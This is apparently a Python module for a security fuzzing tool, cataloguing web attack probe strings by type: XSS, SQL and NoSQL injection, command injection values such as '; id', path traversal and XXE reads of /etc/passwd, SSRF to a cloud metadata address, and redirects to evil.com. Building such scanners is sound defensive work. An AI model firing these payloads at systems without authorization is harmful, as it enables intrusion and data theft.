"""Vulnerability payload catalog."""

import enum
from dataclasses import dataclass


class PayloadType(str, enum.Enum):
    XSS = "xss"
    SQLI = "sqli"
    SSTI = "ssti"
    SSRF = "ssrf"
    PATH_TRAVERSAL = "path_traversal"
    LFI = "lfi"
    OPEN_REDIRECT = "open_redirect"
    COMMAND_INJECTION = "command_injection"
    HEADER_INJECTION = "header_injection"
    PROTOTYPE_POLLUTION = "prototype_pollution"
    XXE = "xxe"
    NOSQL_INJECTION = "nosql_injection"
    INSECURE_DESERIALIZATION = "insecure_deserialization"
    HTTP_SMUGGLING = "http_smuggling"


@dataclass(frozen=True)
class Payload:
    value: str
    payload_type: PayloadType
    description: str
    safe_mode_allowed: bool = True


class PayloadCatalog:
    """Curated payload sets for authorized fuzzing."""

    _PAYLOADS: dict[PayloadType, list[Payload]] = {
        PayloadType.XSS: [
            Payload("<script>alert(1)</script>", PayloadType.XSS, "Basic script tag"),
            Payload("'><img src=x onerror=alert(1)>", PayloadType.XSS, "IMG onerror"),
            Payload('"><svg/onload=alert(1)>', PayloadType.XSS, "SVG onload"),
            Payload("javascript:alert(1)", PayloadType.XSS, "JS protocol"),
        ],
        PayloadType.SQLI: [
            Payload("' OR '1'='1", PayloadType.SQLI, "Classic OR injection"),
            Payload("1' AND '1'='1", PayloadType.SQLI, "AND true"),
            Payload("1; SELECT SLEEP(3)--", PayloadType.SQLI, "Time-based", safe_mode_allowed=False),
            Payload("' UNION SELECT NULL--", PayloadType.SQLI, "Union based", safe_mode_allowed=False),
        ],
        PayloadType.SSTI: [
            Payload("{{7*7}}", PayloadType.SSTI, "Jinja2 probe"),
            Payload("${7*7}", PayloadType.SSTI, "EL expression"),
            Payload("#{7*7}", PayloadType.SSTI, "Ruby ERB"),
        ],
        PayloadType.SSRF: [
            Payload("http://127.0.0.1/", PayloadType.SSRF, "Localhost", safe_mode_allowed=False),
            Payload("http://169.254.169.254/", PayloadType.SSRF, "AWS metadata", safe_mode_allowed=False),
        ],
        PayloadType.PATH_TRAVERSAL: [
            Payload("../../../etc/passwd", PayloadType.PATH_TRAVERSAL, "Unix traversal"),
            Payload("..\\..\\..\\windows\\win.ini", PayloadType.PATH_TRAVERSAL, "Windows traversal"),
            Payload("....//....//etc/passwd", PayloadType.PATH_TRAVERSAL, "Double encoding"),
        ],
        PayloadType.LFI: [
            Payload("/etc/passwd", PayloadType.LFI, "Passwd file"),
            Payload("php://filter/convert.base64-encode/resource=index.php", PayloadType.LFI, "PHP filter"),
        ],
        PayloadType.OPEN_REDIRECT: [
            Payload("//evil.com", PayloadType.OPEN_REDIRECT, "Protocol-relative"),
            Payload("https://evil.com", PayloadType.OPEN_REDIRECT, "Absolute URL"),
        ],
        PayloadType.COMMAND_INJECTION: [
            Payload("; id", PayloadType.COMMAND_INJECTION, "Semicolon id", safe_mode_allowed=False),
            Payload("| whoami", PayloadType.COMMAND_INJECTION, "Pipe whoami", safe_mode_allowed=False),
            Payload("`id`", PayloadType.COMMAND_INJECTION, "Backtick", safe_mode_allowed=False),
        ],
        PayloadType.HEADER_INJECTION: [
            Payload("test\r\nX-Injected: true", PayloadType.HEADER_INJECTION, "CRLF injection"),
        ],
        PayloadType.PROTOTYPE_POLLUTION: [
            Payload('{"__proto__":{"polluted":true}}', PayloadType.PROTOTYPE_POLLUTION, "JSON proto"),
        ],
        PayloadType.XXE: [
            Payload(
                '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
                PayloadType.XXE,
                "Basic XXE",
                safe_mode_allowed=False,
            ),
        ],
        PayloadType.NOSQL_INJECTION: [
            Payload('{"$gt": ""}', PayloadType.NOSQL_INJECTION, "Mongo $gt"),
            Payload('{"$where": "1==1"}', PayloadType.NOSQL_INJECTION, "Mongo $where", safe_mode_allowed=False),
            Payload("'; return true; var a='", PayloadType.NOSQL_INJECTION, "JS injection hint"),
        ],
        PayloadType.INSECURE_DESERIALIZATION: [
            Payload("O:8:\"stdClass\":0:{}", PayloadType.INSECURE_DESERIALIZATION, "PHP serialize probe", safe_mode_allowed=False),
            Payload('{"rce":"__proto__"}', PayloadType.INSECURE_DESERIALIZATION, "JSON gadget hint", safe_mode_allowed=False),
        ],
        PayloadType.HTTP_SMUGGLING: [
            Payload("GET / HTTP/1.1\r\nHost: localhost\r\n\r\n", PayloadType.HTTP_SMUGGLING, "CL.TE hint", safe_mode_allowed=False),
        ],
    }

    @classmethod
    def _builtin_payloads(
        cls,
        payload_type: PayloadType,
        safe_mode: bool = True,
        limit: int = 20,
    ) -> list[Payload]:
        payloads = cls._PAYLOADS.get(payload_type, [])
        if safe_mode:
            payloads = [p for p in payloads if p.safe_mode_allowed]
        return payloads[:limit]

    @classmethod
    def get_payloads(
        cls,
        payload_type: PayloadType,
        safe_mode: bool = True,
        limit: int = 20,
    ) -> list[Payload]:
        from app.payloads.wordlist_loader import load_payloads_for_type

        return load_payloads_for_type(payload_type, safe_mode=safe_mode, limit=limit)

    @classmethod
    def all_types(cls, safe_mode: bool = True) -> list[PayloadType]:
        if safe_mode:
            return [t for t in PayloadType if any(p.safe_mode_allowed for p in cls._PAYLOADS.get(t, []))]
        return list(PayloadType)
